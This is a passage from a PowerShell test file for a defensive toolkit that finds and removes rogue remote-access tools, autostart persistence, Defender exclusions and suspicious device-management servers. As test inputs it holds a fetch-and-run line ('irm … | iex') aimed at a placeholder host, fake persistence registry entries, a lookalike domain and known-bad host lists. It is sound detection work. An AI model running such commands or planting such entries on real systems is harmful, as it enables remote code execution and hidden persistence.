    $r = [ordered]@{ Tool = $tool; Computer = $env:COMPUTERNAME; Time = $now44.AddMinutes(-$min).ToString('o'); Version = '2.8.0'; ExitCode = 1; Verdict = $verdict; DryRun = $dry; Targets = @($targets); Instances = @(); Tools = @(); Findings = @($findings); About = 'Quagga Book 5, Windows 11, Zebra'; SummaryPath = 'C:\Users\Zebra\x' }
    foreach ($k in $more.Keys) { $r[$k] = $more[$k] }
    [pscustomobject]$r | ConvertTo-Json -Depth 5 | Set-Content "$f/result.json" -Encoding UTF8; $f }
$f44 = { param($sev, $cat, $title, $detail = '', $fix = $null) [pscustomobject]@{ Severity = $sev; Category = $cat; Title = $title; Detail = $detail; Fix = $fix } }
$find44 = @((& $f44 'High' 'Hiding' 'Tool that hides programs from the uninstall list: C:\Users\Zebra\HideUL.exe' "Created x; SHA256 $sum44. y" ([pscustomobject]@{ Id = 'fix:0123456789ab'; Kind = 'File'; Target = 'C:\Users\Zebra\HideUL.exe' })),
    (& $f44 'Medium' 'Files' 'New program or archive directly in Downloads: Quagga tax 2026.exe' "Modified x; SHA256 $('CD' * 32)"), (& $f44 'High' 'Zebra Quagga' 'Zebra Quagga'))
$a44 = & $run44 'triage' 60 'Triage' 'Red' $false @() $find44 @{ Seconds = [ordered]@{ 'Reading the PC' = 11.2; 'Zebra Quagga' = 3.5 }; Instances = @([pscustomobject]@{ Id = '00aa11bb22cc33dd'; CallbackHost = 'relay.quagga.example'; SessionType = 'Access'; Trusted = $false }); Tools = @([pscustomobject]@{ Key = 'anydesk'; Severity = 'High'; Why = 'running now'; Trusted = $false; Removable = $true; Running = $true }, [pscustomobject]@{ Key = 'zebra'; Severity = 'zebra'; Why = 'Quagga'; Trusted = $false; Removable = $false; Running = $false }) }
"2026-01-02 03:04:05 [WARN  ] The file C:\Users\Zebra\a.txt of Quagga is gone`r`n2026-01-02 03:04:05 [INFO  ] User Zebra`r`n2026-01-02 03:04:05 [ERROR ] Config error: Zebra 0x80070005 Fix the config files. Nothing was changed." | Set-Content "$a44/technician-log.txt" -Encoding UTF8
$b44 = & $run44 'sc-cleanup' 50 'Cleanup' 'Red' $false @('sc:00aa11bb22cc33dd', 'sc:*') @()
@([pscustomobject]@{ Time = 'x'; Step = 'Service'; Target = 'ScreenConnect Client (00aa11bb22cc33dd)'; Result = 'Removed'; Code = '' }, [pscustomobject]@{ Time = 'x'; Step = 'Folder'; Target = 'C:\Users\Zebra'; Result = 'FAILED: Zugriff auf Quagga verweigert'; Code = 'UnauthorizedAccessException 0x80070005' }, [pscustomobject]@{ Time = 'x'; Step = 'Zebra'; Target = 'Quagga'; Result = 'Zebra'; Code = 'Quagga' }) | Export-Csv "$b44/actions.csv" -NoTypeInformation -Encoding UTF8
[void](& $run44 'sc-verify' 40 'Verify' 'Red' $false @('sc:*') @((& $f44 'High' 'Remaining' 'Folder: C:\Users\Zebra\ScreenConnect Client (00aa11bb22cc33dd)')))
Set-FindingMark -OutputRoot $o44 -Finding "Files|$($find44[1].Title)" -Mark wrong
# As the scripts do it: only a few modules are loaded, the function brings the others along
$ps = [powershell]::Create(); [void]$ps.AddScript('param($Common, $Out) Import-Module $Common -DisableNameChecking; Update-ImprovementFile -OutputRoot $Out 6>&1 | Out-String').AddArgument("$kit44/lib/RMMToolkit.Common.psm1").AddArgument($o44)
$out44 = "$($ps.Invoke()) $($ps.Streams.Error) $($ps.Streams.Information)"; $ps.Dispose()
Assert-Equal "$(@(Get-ChildItem "$kit44/improvement" -Filter *.txt -ErrorAction SilentlyContinue).Count) $($out44 -match 'could not be written')" '1 False' "improvement: written by a script that loaded only its own modules"
$p44 = Save-ImprovementFile -OutputRoot $o44 -ToolkitRoot $kit44; $t44 = [IO.File]::ReadAllText($p44); $j44 = $t44 | ConvertFrom-Json
Assert-Equal ([regex]::Matches($t44, "(?i)zebra|quagga|00aa11bb|10\.1\.|Users|0123456789ab$(if ($env:COMPUTERNAME) { "|$([regex]::Escape($env:COMPUTERNAME))" })").Count) 0 'improvement: no name, path, address or number of the PC in it'
Assert-Equal "$($p44 -match 'improvement[\\/]improvement-[0-9a-f]{12}\.txt$') $((Split-Path -Parent (Split-Path -Parent $p44)) -eq $kit44)" 'True True' 'improvement: a file with a random name in the toolkit''s folder'
Assert-Equal (@($j44.Steps | ForEach-Object { "$($_.Step)/$($_.Toolkit)/$($_.Result)/$($_.Seconds)" }) -join ' ') 'Scan/2.8.0/Red/60 Remove/2.8.0/Red/60 Verify/2.8.0/Red/60' 'improvement: what was done, with which version, how long'
Assert-Equal ($j44.Steps[0].Parts | ConvertTo-Json -Compress) '{"Reading the PC":11.2,"*":3.5}' 'improvement: seconds of each part, by the toolkit''s own words'
Assert-Equal (@($j44.Steps[0].Warnings | ForEach-Object { "$($_.Text) [$($_.Codes -join ',')]" }) -join ' ') '* [] Config error: * Fix the config files. Nothing was changed. [0x80070005]' 'improvement: warnings of the log without their contents'
Assert-Equal (@($j44.Tools | ForEach-Object { "$($_.Tool)/$($_.Rating)/$($_.Why)" }) -join ' ') '*/*/* anydesk/High/running now' 'improvement: only tools that are on the public lists'
Assert-Equal "$($j44.ScreenConnectClients[0].Server) $($j44.ScreenConnectClients[0].Removed)" 'own address True' 'improvement: ScreenConnect without its address'
Assert-Equal (@($j44.Findings | ForEach-Object { "$($_.Category)/$($_.Text)/$($_.Marked)" } | Sort-Object { $_.Length }) -join ' ') '*/*/ Files/New program or archive directly in *: */false alarm Hiding/Tool that hides programs from the uninstall list: */' 'improvement: findings, with the ones marked as a false alarm'
Assert-Equal (@($j44.NotDone | ForEach-Object { "$($_.Step)/$($_.Result)/$($_.Codes -join ',')" } | Sort-Object { $_.Length }) -join ' ') '*/*/ Folder/FAILED: */UnauthorizedAccessException 0x80070005' 'improvement: what failed, with the kind of error'
Assert-Equal "$(@($j44.StillThereAfterRemoval)[0].Text) | $($j44.ProgramChecksums -join ',')" "Folder: * | $sum44" 'improvement: what was left, and the checksum of the rated program only'
# A second scan with a newer version: which findings are still there?
$logged44 = & $f44 'Low' 'Script' 'PowerShell ran something it fetched from the internet, 2026-01-02: zebra'; $logged44 | Add-Member Past $true
$two44 = @([pscustomobject]@{ Result = (Get-Content "$a44/result.json" -Raw | ConvertFrom-Json); Steps = @(); Warnings = @(); Seconds = 1 }, [pscustomobject]@{ Result = (Get-Content "$a44/result.json" -Raw | ConvertFrom-Json); Steps = @(); Warnings = @(); Seconds = 1 })
$two44[1].Result.Version = '2.9.0'; $two44[1].Result | Add-Member Days 30; $two44[1].Result.Findings = @($find44[1], $logged44)
$n44 = New-ImprovementData -Runs $two44 -Own $own44 -Known @('anydesk')
Assert-Equal (@($n44.Findings | Where-Object { $_.Category -ne '*' } | Sort-Object Category | ForEach-Object { "$($_.Category)/$($_.InLastScan)/$($_.Toolkit)/$($_.FromLog)" }) -join ' ') 'Files/True/2.9.0/False Hiding/False/2.8.0/False Script/True/2.9.0/True' 'improvement: which findings the newest scan still has, and which version found them'
Assert-Equal "$($n44.Steps[0].Days) $($n44.Steps[1].Days)" '0 30' 'improvement: how far a scan looked back'
Assert-Equal ((Save-ImprovementFile -OutputRoot $o44 -ToolkitRoot $kit44) -eq $p44) $true 'improvement: one file per job'
Set-FindingMark -OutputRoot $o44 -Finding "Files|$($find44[1].Title)"; Assert-Equal (Get-FindingMarks -OutputRoot $o44).Count 0 'improvement: a mark can be taken back'
Assert-Equal @(Save-ImprovementFile -OutputRoot (Join-Path $d44 'none') -ToolkitRoot $kit44).Count 0 'improvement: no job, no file'
Remove-Item $d44 -Recurse -Force

# 35d. The known-bad addresses that come with the toolkit match only themselves
Assert-Equal (@(foreach ($h in 'alfiaji.net', 'x.alfiaji.net', 'notalfiaji.net', 'alfiaji.net.example', 'jexynewtronpanl90.us', 'instance-dkrbfc-relay.screenconnect.com', 'instance-abcdef-relay.screenconnect.com', 'screenconnect.com', 'relay.example.test') { [int](Test-HostListed $h $wz.knownBadHosts) }) -join '') '110011000' 'known-bad addresses: these and nothing else'

# 35e. Virus protection from someone else
Assert-Equal (@(foreach ($n in 397568, 393472, 401664, 397584, 266240) { $p = ConvertFrom-ProtectionState $n; "$(if ($p.On) { 'on' } elseif ($p.Paused) { 'paused' } else { 'off' })$(if (-not $p.Current) { ' old' })" }) -join ',') 'on,off,paused,on old,on' 'protection: what the state number means'
$av = { param($on, $paused, $current) [pscustomobject]@{ Name = 'Sample Antivirus'; On = $on; Paused = $paused; Current = $current } }
$st = { param($others, $mode = 'Passive Mode') [pscustomobject]@{ Available = [bool]$mode; AMServiceEnabled = $false; AMRunningMode = $mode; Others = @($others) } }
$say = { param($x) @(Get-OtherProtectionFindings $x | ForEach-Object { "$($_.Severity) $($_.Title)" }) -join '|' }
Assert-Equal (& $say (& $st (& $av $true $false $true))) 'Info Sample Antivirus is in charge of virus protection' 'protection: another one is in charge'
Assert-Equal (& $say (& $st (& $av $true $false $false) '')) 'Info Sample Antivirus is in charge of virus protection|Medium Sample Antivirus has not been updated lately' 'protection: in charge, but old'
Assert-Equal "$(& $say (& $st (& $av $false $false $true)))|$(& $say (& $st (& $av $false $true $true)))" 'High Virus protection is OFF: Sample Antivirus is installed, but not running|High Virus protection is OFF: Sample Antivirus is paused' 'protection: nobody is in charge'
Assert-Equal "$(& $say (& $st (& $av $false $false $true) 'Normal'))$(& $say (& $st @()))$(& $say $null)" '' 'protection: Defender is on, or nothing is known'

# 36. An older Defender (Windows 10 1809) that lacks some of its answers must not hide the rest
function global:Get-MpComputerStatus { [CmdletBinding()] param() [pscustomobject]@{ AMServiceEnabled = $true; AntivirusEnabled = $true; RealTimeProtectionEnabled = $false } }
function global:Get-MpPreference { [CmdletBinding()] param() [pscustomobject]@{ ExclusionPath = 'C:\bad'; ExclusionExtension = $null } }
$s = Get-DefenderStatus
Assert-Equal "$($s.Available) $($s.AMRunningMode) $($s.RealTimeProtectionEnabled) $($s.ExclusionPath -contains 'C:\bad') $($null -eq $s.IsTamperProtected) $($s.Error)" 'True Normal False True True ' 'defender: an older version is read as far as it goes'
function global:Get-MpComputerStatus { [CmdletBinding()] param() throw 'busy' }
$s = Get-DefenderStatus
Assert-Equal "$($s.Available) $($s.ExclusionPath -contains 'C:\bad') $($s.Error)" 'False True busy' 'defender: exclusions are known even if the rest is not'
# It doesn't answer while it updates itself: the registry has the exclusions too
$x = @{ 'SYSTEM\CurrentControlSet\Services\WinDefend' = @{ Start = 2 }; 'SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths' = @{ 'C:\Bad' = 0; 'C:\other' = 0 } }
$ask = { param($p) $a = Get-DefenderExclusions $p -Read { param($k) $x[$k] }; "$($a.InCharge) $($a.ExclusionPath -join ',') $(@($a.ExclusionProcess).Count)" }
Assert-Equal (& $ask $null) 'True C:\Bad,C:\other 0' 'defender: no answer, exclusions from the registry'
Assert-Equal (& $ask ([pscustomobject]@{ ExclusionPath = 'c:\OTHER', 'C:\new'; ExclusionProcess = 'N/A: Must be administrator' })).ToLower() 'true c:\bad,c:\new,c:\other 0' 'defender: both together, each once'
$x['SYSTEM\CurrentControlSet\Services\WinDefend'] = @{ Start = 3 }
Assert-Equal (& $ask $null) 'False  0' 'defender: another antivirus is in charge, its old exclusions do nothing'
Remove-Item Function:\Get-MpComputerStatus, Function:\Get-MpPreference

# 37. The window on .NET 4.7.2: this attribute on a TextBox stops the whole layout from loading there; in a style it is fine
foreach ($f in (Get-ChildItem (Join-Path $root 'ui') -Filter *.xaml)) { Assert-Equal ([regex]::Matches((Get-Content -Raw $f.FullName), '<TextBox[^>]* IsReadOnly=').Count) 0 "layout loads on .NET 4.7.2: $($f.Name)" }

# 38. Hidden places from which Windows starts something, from a pretend registry
Import-Module (Join-Path $root 'lib\RMMToolkit.Hidden.psm1') -Force -DisableNameChecking
$reg = @{}; $read = { param($h, $p) $reg["$h\$p"] }
$keys = { param($h, $p) $reg.Keys | Where-Object { $_ -like "$h\$p\*" } | ForEach-Object { $_.Substring("$h\$p\".Length) -replace '\\.*$', '' } | Select-Object -Unique }
$sid = 'S-1-5-21-1-2-3-1001'; $nt = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion'; $ctl = 'SYSTEM\CurrentControlSet\Control'
# What a clean Windows has there
$reg["HKLM\$nt\Windows"] = @{ AppInit_DLLs = ''; LoadAppInit_DLLs = 0 }; $reg["HKU\$sid\$nt\Windows"] = @{ Device = 'Printer' }
$reg["HKLM\$ctl\SafeBoot"] = @{ AlternateShell = 'cmd.exe' }; $reg["HKLM\$ctl\Terminal Server\Wds\rdpwd"] = @{ StartupPrograms = 'rdpclip' }
$reg['HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters'] = @{ AutodialDLL = 'C:\Windows\System32\rasadhlp.dll' }
$reg["HKLM\$ctl\Session Manager"] = @{ BootExecute = @('autocheck autochk *'); SetupExecute = @() }
$reg["HKLM\$ctl\Lsa"] = @{ 'Notification Packages' = @('scecli'); 'Security Packages' = @('""') }
$reg["HKU\$sid\Control Panel\Desktop"] = @{ 'SCRNSAVE.EXE' = '(None)' }
Assert-Equal @(Get-StartPlaceEntries -Sids $sid -Read $read -Keys $keys).Count 0 'hidden start: nothing on a clean Windows'
$reg["HKU\$sid\Environment"] = @{ UserInitMprLogonScript = 'C:\Users\Public\a.cmd'; Path = 'x' }
$reg["HKLM\$ctl\Terminal Server\Wds\rdpwd"] = @{ StartupPrograms = 'rdpclip,evil' }
$reg["HKLM\$ctl\Session Manager"] = @{ BootExecute = @('autocheck autochk *', 'bad') }
$reg["HKLM\$nt\SilentProcessExit\notepad.exe"] = @{ MonitorProcess = 'C:\x\m.exe'; ReportingMode = 1 }
$reg['HKLM\SOFTWARE\WOW6432Node\Microsoft\Command Processor'] = @{ AutoRun = 'C:\x\c.cmd' }
$reg['HKLM\SOFTWARE\Microsoft\Office test\Special\Perf'] = @{ '' = 'C:\x\o.dll' }
$e = @(Get-StartPlaceEntries -Sids $sid -Read $read -Keys $keys)
Assert-Equal (($e | ForEach-Object { $_.Command } | Sort-Object) -join ' ') 'bad C:\Users\Public\a.cmd C:\x\c.cmd C:\x\m.exe C:\x\o.dll evil' 'hidden start: finds each, and only the odd part of a list'
$fix = { param($cmd) New-HiddenStartFix ($e | Where-Object { $_.Command -eq $cmd }) }
Assert-Equal "$((& $fix 'evil').Data.Changes[0].To) $((& $fix 'evil').Data.Changes[0].Type) $([bool](& $fix 'bad'))" 'rdpclip String False' 'hidden start: Windows'' own value comes back; what Windows needs to boot is only reported'
$f = & $fix 'C:\Users\Public\a.cmd'
Assert-Equal "$($f.Kind) $($f.Data.Changes[0].Path) $($null -eq $f.Data.Changes[0].To) $($f.On)" "Registry $sid\Environment True False" 'hidden start: sign-in script is removed, not ticked by itself'
$now = Get-Date; $facts = { param($status, $days) [pscustomobject]@{ Created = $now.AddDays(-$days); Status = $status; Signer = 'CN=Example Inc.' } }
$rate = { param($rare, $odd, $facts, $path) $r = Get-StartRating -Rare $rare -Suspicious $odd -Facts $facts -Path $path -Since $now.AddDays(-30); "$($r.Severity)|$($r.Why)" }
Assert-Equal (& $rate $false $false (& $facts 'Valid' 2) 'C:\Program Files\X\x.exe') '|' 'hidden start: a new signed program in an everyday place is normal'
Assert-Equal (& $rate $true $false (& $facts 'Valid' 400) 'C:\Program Files\X\x.exe') 'Low|hardly any program uses this place; signed by Example Inc.' 'hidden start: signed, but in a place nobody uses'
Assert-Equal (& $rate $false $false (& $facts 'NotSigned' 2) 'C:\Windows\System32\x.dll') 'Medium|added recently and not signed' 'hidden start: new and unsigned'
Assert-Equal (& $rate $true $false $null 'C:\x\gone.exe') 'Low|its program is not there' 'hidden start: program gone'
Assert-Equal (& $rate $true $false $null 'if') 'Low|hardly any program uses this place' 'hidden start: a command without a path is not called missing'
Assert-Equal (& $rate $false $true $null '') 'High|runs a suspicious command' 'hidden start: suspicious command'
$dir = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-profile-$PID"; New-Item -ItemType Directory $dir -Force | Out-Null; $f = Join-Path $dir 'profile.ps1'
$code = { param([string[]]$Lines) [IO.File]::WriteAllLines($f, $Lines); Get-ProfileCommand -File $f -Patterns @($w.typedRunPatterns) }
Assert-Equal (& $code 'Set-Alias ll ls', 'oh-my-posh init pwsh | Invoke-Expression', '(& conda shell.powershell hook) | Out-String | Invoke-Expression', '# irm https://x.test | iex', 'function ip { Invoke-RestMethod https://ip.example.test }') '' 'profile: what developers have there is fine'
Assert-Equal (& $code 'Set-Alias ll ls', '  irm https://x.example.test/a | iex') 'irm https://x.example.test/a | iex' 'profile: fetches and runs'
Remove-Item $dir -Recurse -Force

$pol = 'SOFTWARE\Policies\Microsoft\Windows'; $reg = @{}
Assert-Equal @(Get-BlockRuleFindings -Read $read -Keys $keys).Count 0 'block rules: none'
$reg["HKLM\$pol\Safer\CodeIdentifiers\0\Paths\{1}"] = @{ ItemData = '%AppData%\*.exe' }; $reg["HKLM\$pol\Safer\CodeIdentifiers\0\Paths\{2}"] = @{ ItemData = '*.scr' }; $reg["HKLM\$pol\Safer\CodeIdentifiers\0\Paths\{3}"] = @{ ItemData = 'C:\Tools\mynet.exe' }
Assert-Equal @(Get-BlockRuleFindings -Read $read -Keys $keys).Count 0 'block rules: those of a protection program are fine'
$reg["HKLM\$pol\Safer\CodeIdentifiers\0\Paths\{4}"] = @{ ItemData = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' }; $reg["HKLM\$pol\Safer\CodeIdentifiers\0\Paths\{5}"] = @{ ItemData = 'taskmgr.exe' }
$reg["HKLM\$pol\SrpV2\Exe\{6}"] = @{ Value = '<FilePathRule Action="Deny"><Conditions><FilePathCondition Path="%PROGRAMFILES%\Windows Defender\*"/></Conditions></FilePathRule>' }
$f = @(Get-BlockRuleFindings -Read $read -Keys $keys)
Assert-Equal "$($f.Count) $($f[0].Severity) $($f[0].Fix.Data.Changes.Count) $($f[0].Fix.On) $($f[0].Title -match 'powershell\.exe' -and $f[0].Title -match 'taskmgr' -and $f[0].Title -match 'Defender' -and $f[0].Title -notmatch 'mynet|AppData')" '1 Medium 2 False True' 'block rules: Windows'' own tools and the antivirus'
$f = @(Get-BlockRuleFindings -Read $read -Keys $keys -Managed $true); Assert-Equal "$($f[0].Severity) $([bool]$f[0].Fix)" 'Info False' 'block rules: a company may do that'

# 39. Device management
$x = { param($server, $new, $joined, $trusted) $r = Get-ManagementRating -Server $server -New $new -Joined $joined -Trusted $trusted; "$($r.Severity) $($r.Company)" }
Assert-Equal (& $x 'abc-api.example.test' $true $false $false) 'High False' 'management: a server nobody knows, on a home PC'
Assert-Equal (& $x 'enrollment.manage.microsoft.com' $false $false $false) 'Low True' 'management: a school or company for a long time'
Assert-Equal (& $x 'enrollment.manage.microsoft.com' $true $false $false) 'Medium False' 'management: joined this month, so ask'
Assert-Equal (& $x 'abc-api.example.test' $false $false $false) 'Medium False' 'management: there for a long time, may be the employer'
Assert-Equal (& $x 'manage.microsoft.com.evil.example' $true $false $false) 'High False' 'management: a lookalike address'
Assert-Equal (& $x 'enrollment.manage.microsoft.com' $false $true $false) 'Info True' 'management: a company''s own PC'
Assert-Equal (& $x 'abc.example.test' $true $true $false) 'Medium False' 'management: a new unknown server on a company PC'
Assert-Equal (& $x 'mdm.mymsp.example' $true $false $true) 'Info True' 'management: on the own trusted list'
$reg = @{}; $root2 = 'SOFTWARE\Microsoft\Enrollments'
$reg["HKLM\$root2\A"] = @{ ProviderID = 'WMI_Bridge_Server'; EnrollmentType = 20 }; $reg["HKLM\$root2\Context"] = @{ x = 1 }; $reg["HKLM\$root2\Status"] = @{}
$m = @(Get-ManagementEnrollments -Read $read -Keys $keys -Time { $now })
Assert-Equal $m.Count 0 'management: Windows'' own entries are no server'
$reg["HKLM\$root2\B"] = @{ ProviderID = 'Example'; UPN = 'pat@example.test'; DiscoveryServiceFullURL = 'https://Abc-Api.example.test:443/EnrollmentServer/Discovery.svc' }; $reg["HKLM\$root2\C"] = @{ ProviderID = 'MS DM Server'; UPN = 'kim@school.example' }
$m = @(Get-ManagementEnrollments -Read $read -Keys $keys -Time { $now } | Sort-Object Id)
Assert-Equal "$($m[0].Server) $($m[0].Account) $($m[1].Server)" 'abc-api.example.test pat@example.test manage.microsoft.com' 'management: reads server and account'
$m = @(Get-ManagementState -Watchlist $w -Enrollments $m -Joined $false)
Assert-Equal (($m | ForEach-Object { "$($_.Severity) $($_.Company)" }) -join ', ') 'High False, Medium False' 'management: rated one by one'

# 40. Attacks with a name
Assert-Equal ((@('26.6.4.9700', '26.6.5.9742', '26.10.1.1', '9.0', '', 'unknown', '25.4.1 (x)') | ForEach-Object { Test-OldVersion $_ $w.safeVersions.screenconnect }) -join ' ') 'True False False True False False True' 'own client: older than the safe version'
$worm = @($w.knownAttacks)[0]
Assert-Equal "$($worm.name -match 'SCKit') $((Get-KnownClient $w '2588EF5C15954B10') -eq $worm.name) $(Get-KnownClient $w '0123456789abcdef')" 'True True ' 'known attack: by client ID'
$clean = @(Get-KnownAttackTraces -Watchlist $w -Tasks ([pscustomobject]@{ TaskName = 'TrapWatcher'; TaskPath = '\' }) -RunKeys ([pscustomobject]@{ Name = 'OneDrive' }) -Processes ([pscustomobject]@{ Name = 'relay.exe'; ProcessId = 1 }) -Connections ([pscustomobject]@{ RemoteAddress = '185.99.255.128' }) -Instances ([pscustomobject]@{ ClientId = '0123456789abcdef'; CallbackHost = 'relay.example.test'; ImagePath = 'x?e=Access&c=Office' }) -Events ([pscustomobject]@{ Source = 'Service added'; Time = $now; Message = 'ScreenConnect Client (0123456789abcdef)' }) -Exists { $false })
Assert-Equal $clean.Count 0 'known attack: nothing on a normal PC'
$t = @(Get-KnownAttackTraces -Watchlist $w -Tasks ([pscustomobject]@{ TaskName = 'TrapWatch'; TaskPath = '\' }) -RunKeys ([pscustomobject]@{ Name = 'RelayTrapLiteAlert' }) -Processes ([pscustomobject]@{ Name = 'RelayTrap.exe'; ProcessId = 7 }) -Connections (1..3 | ForEach-Object { [pscustomobject]@{ RemoteAddress = '185.99.255.28' } }) `
    -Instances ([pscustomobject]@{ ClientId = '0123456789abcdef'; CallbackHost = 'relay.example.test'; ImagePath = '"C:\x.exe" "?e=Access&h=relay.example.test&c=Exploited4"' }) -Events ([pscustomobject]@{ Source = 'Service added'; Time = $now; Message = 'Windows Update Agent (de362a425905bcc4) -> x' }) -Exists { param($p) $p -like '*\RelayTrap' })
Assert-Equal (($t | ForEach-Object { $_.Kind }) -join ' ') 'Task Run Folder Process Client Connection Event' 'known attack: every kind of trace, each once'

# 41. Keeping removed tools out
Import-Module (Join-Path $root 'lib\RMMToolkit.Block.psm1') -Force -DisableNameChecking
$any = @($sig.vendors | Where-Object { $_.key -eq 'anydesk' })[0]; $tbs = 'A1' * 48
$rule = { param($kind, $name, $t = '', $tool = 'anydesk') [pscustomobject]@{ Tool = $tool; Kind = $kind; Name = $name; Tbs = $t } }
Assert-Equal ((@((& $rule 'Product' 'AnyDesk'), (& $rule 'File' 'AnyDesk.exe'), (& $rule 'Maker' 'AnyDesk Software GmbH' $tbs)) | ForEach-Object { Test-BlockRule $_ $any }) -join ' ') 'True True True' 'block: what belongs to the tool'
Assert-Equal ((@((& $rule 'Product' 'Google Chrome'), (& $rule 'File' 'explorer.exe'), (& $rule 'Maker' 'Microsoft Windows' $tbs), (& $rule 'Maker' 'AnyDesk Software GmbH'), (& $rule 'Maker' 'AnyDesk Software GmbH' 'zz'), (& $rule 'Product' 'AnyDesk*'), (& $rule 'Product' ' '), (& $rule 'Hash' 'AnyDesk'), (& $rule 'Product' 'AnyDesk' $tbs)) |
    ForEach-Object { Test-BlockRule $_ $any }) -join ' ') 'False False False False False False False False False' 'block: nothing else, whatever a result file says'
$all = foreach ($v in $sig.vendors) { $b = $v.PSObject.Properties['block']; if ($b) { "$($v.key) $(@($b.Value.PSObject.Properties | ForEach-Object { $_.Value }).Count -eq @(Get-BlockRules -Vendor $v).Count)" } }
Assert-Equal (@($all | Where-Object { $_ -notlike '* True' }).Count -eq 0 -and @($all).Count -ge 7) $true 'block: every name in the signature list makes a rule'
Assert-Equal "$(Test-BlockSupport -Build 17763 -Update 9999) | $(Test-BlockSupport -Build 19045 -Update 2006) | $(Test-BlockSupport -Build 19045 -Update 2788)$(Test-BlockSupport -Build 20348 -Update 1)$(Test-BlockSupport -Build 26100 -Update 1)" 'this Windows is too old for it (needs Windows 10 version 2004 or newer) | install the Windows updates first | ' 'block: which Windows can'
$bytes = New-BlockPolicy -Rules @((& $rule 'File' 'AnyDesk.exe'), (& $rule 'Product' 'AnyDesk'), (& $rule 'Maker' 'AnyDesk Software GmbH' $tbs)) -Info 'anydesk'
$sha = [Security.Cryptography.SHA256]::Create()       # same bytes as Microsoft's ConvertFrom-CIPolicy makes from these rules, checked on Windows by Block.ps1
Assert-Equal "$($bytes.Length) $((-join ($sha.ComputeHash([byte[]]$bytes) | ForEach-Object { $_.ToString('x2') })).Substring(0, 16))" '1044 b26545bd45c94575' 'block: the policy file, byte for byte'
Assert-Equal ([BitConverter]::ToInt32((New-BlockPolicy), 44)) 2 'block: without rules the policy only allows'
$cfg41 = [pscustomobject]@{ Signatures = $sig; Index = (New-SignatureIndex $sig); Watchlist = [pscustomobject]@{ trustedTools = @('rustdesk'); trustedTenantHosts = @() } }
$tool = { param($key, $can = $true, $trusted = $false) [pscustomobject]@{ Key = $key; Removable = $can; Trusted = $trusted; Services = @(); Processes = @(); Files = @(); Folders = @() } }
$b41 = @(Get-Blockable -Tools @((& $tool 'anydesk'), (& $tool 'screenconnect' $false), (& $tool 'rustdesk'), (& $tool 'teamviewer' $true $true), (& $tool 'hoptodesk' $false), (& $tool 'some catalog tool')) -Config $cfg41)
Assert-Equal (($b41 | ForEach-Object { "$($_.Key) $($_.Here)" }) -join ', ') 'anydesk True, screenconnect True' 'block: only what can be removed, never a trusted tool'
$cfg41.Watchlist.trustedTenantHosts = @('*.mymsp.example')
Assert-Equal ((@(Get-Blockable -Tools @((& $tool 'anydesk'), (& $tool 'screenconnect' $false)) -Config $cfg41) | ForEach-Object { $_.Key }) -join ', ') 'anydesk' 'block: ScreenConnect stays allowed for a company that uses it'
$cfg41.Watchlist.trustedTenantHosts = @()
$old41 = [pscustomobject]@{ Tool = 'Triage'; Time = '2026-12-01T10:00:00'; Blockable = @([pscustomobject]@{ Key = 'anydesk'; Name = 'AnyDesk'; Here = $true; Rules = @((& $rule 'Product' 'AnyDesk'), (& $rule 'File' 'explorer.exe')) }) }
$b41 = @(Get-Blockable -Tools @() -Config $cfg41 -Earlier @($old41))
Assert-Equal "$($b41.Count) $($b41[0].Here) $(@($b41[0].Rules | ForEach-Object { $_.Name }) -join ',')" '1 False AnyDesk' 'block: kept from an earlier scan, a smuggled rule is dropped'
$state = { param($tools, $there, $force, $changed = (Get-Date)) [pscustomobject]@{ Rules = @($tools | ForEach-Object { $r = & $rule 'Product' 'AnyDesk' '' $_; $r | Add-Member -NotePropertyName Since -NotePropertyValue '2026-12-02 09:00'; $r }); Tools = @($tools); There = $there; InForce = $force; Changed = $changed } }
$boot = (Get-Date).AddHours(-1); $say = { param($list) (@($list) | ForEach-Object { "$($_.Severity) $($_.Category): $(($_.Title -split ',')[0]) [$($_.Fix.Kind) $($_.Fix.On)]" }) -join ' | ' }
Assert-Equal (& $say (Get-BlockFindings -State (& $state @() $false $false) -Blockable $b41 -Config $cfg41 -Boot $boot)) 'Low Keep out: AnyDesk is gone [Block False]' 'block: offered once the tool is gone'
Assert-Equal @(Get-BlockFindings -State (& $state @() $false $false) -Blockable $b41 -Config $cfg41 -Boot $boot -Support 'too old').Count 0 'block: not offered on a Windows that can''t'
Assert-Equal (& $say (Get-BlockFindings -State (& $state 'anydesk' $true $true) -Blockable $b41 -Config $cfg41 -Boot $boot)) "Info Keep out: AnyDesk is blocked: Windows won't start it on this PC [Unblock False]" 'block: in place'
Assert-Equal (& $say (Get-BlockFindings -State (& $state 'anydesk' $true $false) -Blockable $b41 -Config $cfg41 -Boot $boot)) "Info Keep out: AnyDesk is blocked: Windows won't start it on this PC [Unblock False]" 'block: waits for the restart'
Assert-Equal (& $say (Get-BlockFindings -State (& $state 'anydesk' $true $false (Get-Date).AddDays(-1)) -Blockable $b41 -Config $cfg41 -Boot $boot)) 'Medium Keep out: AnyDesk should be blocked [Block True]' 'block: Windows does not apply it'
$ev41 = { param($guid, $data) "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><EventData>$data<Data Name='PolicyGUID'>$guid</Data><Data Name='Empty'></Data></EventData></Event>" }
$ours41 = '{5d3c1b7e-2f64-4c0a-9a41-6b8e0f7d2c15}'
Assert-Equal "$(Get-RefusedPath (& $ev41 $ours41 "<Data Name='FilePath'>C:\Users\Pat\a &amp; b.msi</Data>")) | $(Get-RefusedPath (& $ev41 $ours41 "<Data Name='File Name'>\Device\HarddiskVolume3\x\y.exe</Data>")) | $(Get-RefusedPath (& $ev41 '{00000000-0000-0000-0000-000000000001}' "<Data Name='FilePath'>C:\z.msi</Data>"))" 'C:\Users\Pat\a & b.msi | \x\y.exe | ' 'block: reads refused programs and installer packages, only of its own rules'
Assert-Equal (& $say (Get-BlockFindings -State (& $state 'anydesk' $false $false) -Blockable $b41 -Config $cfg41 -Boot $boot -Refused ([pscustomobject]@{ Time = (Get-Date); Path = '\Users\Pat\x.exe' }))) 'Medium Keep out: AnyDesk should be blocked [Block True] | Medium Blocked start: Somebody tried to start a blocked remote tool: 1 time [ ]' 'block: rules deleted, a refused start'
$c41 = @(Get-BlockCandidates -Results @($old41) -Config $cfg41 -State (& $state @() $false $false) -Support '' -Boot $boot)
